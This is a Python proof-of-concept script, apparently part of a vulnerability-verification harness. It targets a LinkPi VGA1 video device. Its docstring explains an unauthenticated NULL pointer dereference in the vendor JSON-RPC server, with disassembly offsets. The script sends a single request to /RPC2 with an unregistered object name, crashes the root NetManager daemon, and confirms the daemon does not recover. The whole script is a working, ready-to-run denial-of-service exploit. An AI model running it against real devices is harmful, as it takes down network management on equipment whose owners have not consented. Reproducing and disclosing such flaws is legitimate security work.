#!/usr/bin/env python3
"""VULN-jsonrpc-null-deref-netmanager-dos - LinkPi VGA1 20260930 unauthenticated
NULL pointer dereference in the vendor JSON-RPC server (libLinkBase
JsonRPCServer::call), reached through nginx /RPC2 -> /link/bin/NetManager.

This is the NetManager variant of the VGA1 Monitor finding
(VULN-jsonrpc-null-deref-dos, /RPC6 -> /link/bin/Monitor).  Both daemons link the
same vendor library /usr/lib/libLinkBase.so.1.0.0 (ARM32 EABI5, sha256
5ad6d9247934d9e55db3cab3fd04985cc6af5abecd744c58e896a7a29912156e), and both
expose the same JsonRPCServer.

Chain:
    POST /RPC2  ->  nginx web.conf: location /RPC2 { proxy_pass http://127.0.0.1:6002/RPC; }
                ->  /link/bin/NetManager (vendor Qt JSON-RPC daemon, libLinkBase JsonRPCServer,
                    object "net"; started as root by /link/shell/init.sh and kept by
                    /link/shell/app.sh default_programs; listens 127.0.0.1:6002)

    JsonRPCServer::call(QString method, QList<QVariant> params)  [libLinkBase.so.1.0.0 0x2e054]
      splits "object.function" on the first '.', looks the object name up in its
      QMap<QString,QObject*> (this+0x10); on a miss it creates a new map node and
      stores a NULL QObject* (0x2eb18 movne r3,#0 ; 0x2eb20 strne r3,[r4,#0x10] ;
      0x2eb24 str r3,[sp,#0x90]) and then unconditionally calls metaObject() on it:
      0x2e260  ldr r0,[sp,#0x90] ; <= NULL
      0x2e264  ldr r3,[r0]       ; <= NULL dereference -> SIGSEGV

  VGA1 build 20260930 note: NetManager registers the "net" object, so the baseline
  uses the registered object with a known function ("net.getState" -> HTTP 200
  JSON-RPC result).  A known object with an unknown function ("net.no_such_function_zz")
  only returns a JSON-RPC result/error and does NOT crash (control).  A single
  unauthenticated request whose method has an unregistered object prefix (e.g.
  {"method":"rpcz_abcd.no_such_method"}) reaches the NULL dereference and kills
  /link/bin/NetManager.

PoC logic (all through the nginx front-end on port 80, no authentication anywhere):
  1. control : POST /RPC2 "net.getState"            -> HTTP 200 JSON-RPC result (daemon alive)
  1b.control : POST /RPC2 "net.no_such_function_zz" -> HTTP 200 JSON-RPC result/error (known
               object, unknown function: dispatch works, no crash)
  2. control : GET /dashboard.php                   -> 302 /login.php (web UI session gate)
  3. trigger : POST /RPC2 "<unknown object>.no_such_method"
               -> the in-process NULL deref crashes /link/bin/NetManager;
                  nginx answers 502 Bad Gateway for the dying request
  4. verify  : repeat net.getState                  -> still 502 (daemon does not recover)
  5. control : GET /dashboard.php                   -> still 302 (nginx + php-fpm unaffected)

REPRO_NONCE is sent as X-Repro-Nonce on every request, so the capture contains it.

Hard contract (repro-verify.sh):
  - last line: REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>
  - exit 0 PASS / 1 FAIL / 4 UNVERIFIED
"""
import argparse
import json
import os
import secrets
import sys
import time
import traceback
import urllib.error
import urllib.request


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect())
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    if nonce() and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", nonce())
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            body = e.read().decode("utf-8", "replace")
        except Exception:
            body = ""
        return e.code, dict(e.headers or {}), body
    except Exception as e:
        return 0, {}, "<request failed: %s>" % e


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS missing evidence text"
    # Give dumpcap time to flush the last packets to disk before the verifier stops
    # and archives the pcap (on macOS the capture helper cannot signal dumpcap; the
    # archive copy otherwise races the last response/readback frames).
    time.sleep(0.8)
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def jsonrpc(base, rpc_path, method, params):
    payload = json.dumps({"id": 1, "jsonrpc": "2.0", "method": method, "params": params}).encode("utf-8")
    st, hdrs, body = http_request(base + rpc_path, method="POST",
                                  headers={"Content-Type": "application/json"}, data=payload)
    obj = None
    try:
        obj = json.loads(body)
    except Exception:
        pass
    return st, body, obj


def probe_alive(base, rpc_path, timeout=6.0):
    """Baseline request: the object "net" IS registered on NetManager, so net.getState
    answers HTTP 200 with a JSON-RPC result (no crash).  Retries until the daemon is up
    so the PoC is not a race against startup.  Returns (ok, st, body)."""
    deadline = time.time() + timeout
    st, body = 0, ""
    while time.time() < deadline:
        st, body, obj = jsonrpc(base, rpc_path, "net.getState", [])
        if st == 200 and isinstance(obj, dict) and "result" in obj and "error" not in obj:
            return True, st, body
        time.sleep(0.2)
    return False, st, body


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--rpc-path", default="/RPC2",
                    help="nginx location to use (default /RPC2 -> 127.0.0.1:6002 NetManager)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if port is None and args.target.count(":") == 1 and not args.target.startswith("http"):
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if args.target.startswith("http"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if ":" in rest and port is None:
            host, p = rest.rsplit(":", 1)
            port = int(p)
        elif port is None:
            host = rest
            port = 80
        else:
            host = rest.split(":")[0]
    base = "http://%s:%d" % (host, port)
    print("target=%s port=%s rpc=%s nonce=%s" % (host, port, args.rpc_path, nonce() or "<unset>"))

    checks = Checks()
    evidence_parts = []

    # 1. baseline: JSON-RPC daemon behind the nginx reverse proxy answers
    alive, st, body = probe_alive(base, args.rpc_path)
    if not alive:
        finish("UNVERIFIED",
               "RPC backend behind %s is not running (HTTP %s); start the vendor daemon "
               "(e.g. docker exec -d <container> /hostbin/busybox sh -c '. /etc/profile; /qemu-arm-static /link/bin/NetManager') and retry" % (args.rpc_path, st))
    checks.add("baseline: POST %s net.getState -> HTTP 200 JSON-RPC result (daemon alive)" % args.rpc_path,
               True, "HTTP %s body[:100]=%r" % (st, body[:100]))
    evidence_parts.append("baseline %s net.getState -> HTTP %d" % (args.rpc_path, st))

    # 1b. control: a KNOWN object with an UNKNOWN function must not crash
    st_f, body_f, obj_f = jsonrpc(base, args.rpc_path, "net.no_such_function_zz", [])
    err_ok = st_f == 200 and isinstance(obj_f, dict) and ("error" in obj_f or "result" in obj_f)
    checks.add("control: POST %s net.no_such_function_zz -> HTTP 200 JSON-RPC result (known object, no crash)"
               % args.rpc_path, err_ok, "HTTP %s body[:120]=%r" % (st_f, body_f[:120]))

    # 2. control: the web UI is session gated (unauthenticated request is rejected)
    st_w, hdrs_w, _ = http_request(base + "/dashboard.php")
    loc = hdrs_w.get("Location") or hdrs_w.get("location") or ""
    checks.add("control: GET /dashboard.php -> 302 login.php (UI is session gated)",
               st_w in (301, 302, 303, 307) and "login.php" in loc,
               "HTTP %s Location=%r" % (st_w, loc))

    # 3. trigger: unknown object name -> JsonRPCServer::call() NULL dereference
    bad_obj = "rpcz_%s" % secrets.token_hex(4)
    bad_method = bad_obj + ".no_such_method"
    st_c, body_c, _ = jsonrpc(base, args.rpc_path, bad_method, [])
    checks.add("trigger: POST %s method %s -> backend gone (HTTP 502)" % (args.rpc_path, bad_method),
               st_c == 502, "HTTP %s body[:100]=%r" % (st_c, body_c[:100]))
    evidence_parts.append("POST %s %s -> HTTP %d" % (args.rpc_path, bad_method, st_c))

    # 4. verify the daemon stays dead (no spontaneous recovery)
    st_a, body_a, _ = jsonrpc(base, args.rpc_path, "net.getState", [])
    checks.add("verify: repeat net.getState after trigger -> still 502 (daemon crashed)",
               st_a == 502, "HTTP %s body[:100]=%r" % (st_a, body_a[:100]))
    evidence_parts.append("recheck %s net.getState -> HTTP %d" % (args.rpc_path, st_a))

    # 5. control: nginx + php-fpm still serve the web UI -> only the RPC daemon died
    st_w2, hdrs_w2, _ = http_request(base + "/dashboard.php")
    loc2 = hdrs_w2.get("Location") or hdrs_w2.get("location") or ""
    checks.add("control: GET /dashboard.php after trigger -> still 302 (web tier unaffected)",
               st_w2 in (301, 302, 303, 307) and "login.php" in loc2,
               "HTTP %s Location=%r" % (st_w2, loc2))

    # let dumpcap flush the last exchange to disk before repro-verify stops/archives it
    time.sleep(1.5)

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    if checks.all_ok:
        finish("PASS", "; ".join(evidence_parts) +
               "; net.no_such_function_zz -> HTTP 200 error (known object, no crash);"
               " /dashboard.php 302 before and after (nginx/php-fpm unaffected)")
    else:
        failed = [i["name"] for i in checks.items if not i["ok"]]
        finish("FAIL", "failed checks: " + "; ".join(failed))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC exception: %s: %s" % (type(e).__name__, e))
